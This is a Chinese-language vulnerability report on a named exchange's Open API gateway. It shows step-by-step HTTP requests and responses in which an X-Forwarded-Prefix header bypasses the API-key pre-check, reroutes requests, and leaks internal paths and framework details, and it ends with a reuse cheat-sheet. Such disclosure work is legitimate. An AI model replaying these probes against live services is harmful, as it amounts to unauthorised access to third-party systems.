# openapi.bitbaby.com：X-Forwarded-Prefix 触发网关路由改写 + API Key 前置校验跳过（附内部路径泄露）

目标形态：白标交易所 Open API 网关，认证头体系 X-CH-APIKEY / X-CH-SIGN / X-CH-TS，
路径命名空间 `/spot/open/sapi/v1/*`（现货）、`/futures/open/fapi/v1/*`（合约）。
前置：Cloudflare + 阿里云 WAF。零凭据，外网直连。

## 0. 复现环境
- Windows 执行机 + curl（HTTP/2），`--noproxy '*'` 直连 openapi.bitbaby.com:443
- 时间：2026-11-18 11:56–12:05 UTC
- 全部为只读 GET，无任何写入

## 1. 基线：spot 私有路由由 API Key 前置校验保护

```
GET /spot/open/sapi/v1/account HTTP/2
Host: openapi.bitbaby.com
User-Agent: <浏览器 UA>
```
（不带任何 X-CH-* 认证头）

响应：
```
HTTP 200
{"code":"-1002","msg":"You are not authorized to execute this request. The request needs to send an API Key, and we recommend appending the X-CH-APIKEY to all request headers","data":null}
```
约 188 字节。

## 2. 阳性：非空 X-Forwarded-Prefix 使前置校验被跳过（同 URL 对照）

```
GET /spot/open/sapi/v1/account HTTP/2
Host: openapi.bitbaby.com
X-Forwarded-Prefix: /spot/open
```
响应：
```
HTTP 200 (65B)
{"code":"1","msg":"fail","data":null,"message":null,"succ":false}
```
`-1002` 消失，回的是业务兜底 code1 —— 响应体从 ~188B 掉到 ~65B 是稳定判据。

同一对照在 `/spot/open/sapi/v1/openOrders` 上复现：
- 无头：188B `-1002`
- `X-Forwarded-Prefix: /spot/open`：65B `code1`

## 3. 路由改写：futures 请求被改投到 spot 服务

```
GET /futures/open/fapi/v1/time HTTP/2
Host: openapi.bitbaby.com
```
→ 200 / 68B 真实行情
```json
{"timezone":"Coordinated Universal Time","serverTime":...}
```

```
GET /futures/open/fapi/v1/time HTTP/2
Host: openapi.bitbaby.com
X-Forwarded-Prefix: /spot/open
```
→ 200 / 65B `{"code":"1","msg":"fail",...}`（spot 侧兜底）

证明网关是把该头原样前置到请求路径后**重新选路**，而不是忽略该头或简单拒绝。

## 4. 错误页泄露内部路由路径 / requestId / 框架

```
GET /spot/open/sapi/v1/account HTTP/2
Host: openapi.bitbaby.com
X-Forwarded-Prefix: /futures/open
Accept: application/json
```
```json
{
  "timestamp": "...",
  "path": "/futures/open/spot/open/sapi/v1/account",
  "status": 500,
  "error": "Internal Server Error",
  "requestId": "3526f821-97352853"
}
```

```
GET /spot/open/sapi/v1/account HTTP/2
Host: openapi.bitbaby.com
X-Forwarded-Prefix: /futures/open
Accept: text/html
```
→ HTTP 500（301B）Spring Boot Whitelabel Error Page：
```html
<html><body><h1>Whitelabel Error Page</h1>
...<div id='created'>Wed Nov 18 12:04:42 UTC 2026</div>
<div>[9a8cdac4-99069834] There was an unexpected error (type=Internal Server Error, status=500).</div>
</body></html>
```

网关 404 也泄露改写后路径：
```
GET /futures/open/fapi/v1/time HTTP/2
Host: openapi.bitbaby.com
X-Forwarded-Prefix: /spot
```
```json
{"path":"/spot/futures/open/fapi/v1/time","status":404,"error":"Not Found","requestId":"49366929-98977787"}
```

## 5. 证伪 / 边界（定级依据）

- IP 白名单仍未绕过：
```
GET /spot/open/sapi/v1/account HTTP/2
Host: openapi.bitbaby.com
X-CH-APIKEY: <random16hex>
X-CH-SIGN: deadbeef
X-CH-TS: <now_ms>
```
→ 200 / 47B
```json
{"code":"-2200","msg":"Illegal IP","data":null}
```
- 任意前缀变体都无法让 app 命中真实 handler（路由表按改写后的完整路径精确匹配）：
  - `..` 类前缀变体 → 被 Spring Security `StrictHttpFirewall` 400 拦
  - 带 `?` 的变体 → 被网关 500 拦
  - 空值 / 纯空白 XFP → 不跳过校验（必须非空且以 `/` 开头）
- 因此本次未取得 positions / myTrades / balance 等任何 spot 业务数据，
  影响面仅：访问控制实现缺陷（API Key 前置校验可被"路径改写"旁路）+ 内部路由/requestId/框架指纹泄露。

## 6. 复用判据速记

| 观测 | 含义 |
| --- | --- |
| 无头 → 188B `-1002` | 存在 X-CH-APIKEY 前置门 |
| +XFP → 65B `code1` | 前置门在改写路径上被跳过（成立） |
| futures 正常 68B 行情，+XFP → 65B | 网关按 XFP 重新选路（改写成立） |
| +XFP + Accept:json → 500 body 含 `/futures/open/spot/open/...` | 内部路径泄露 |
| 带 APIKEY → 47B `-2200 Illegal IP` | 业务层 IP 白名单仍生效（不能取数） |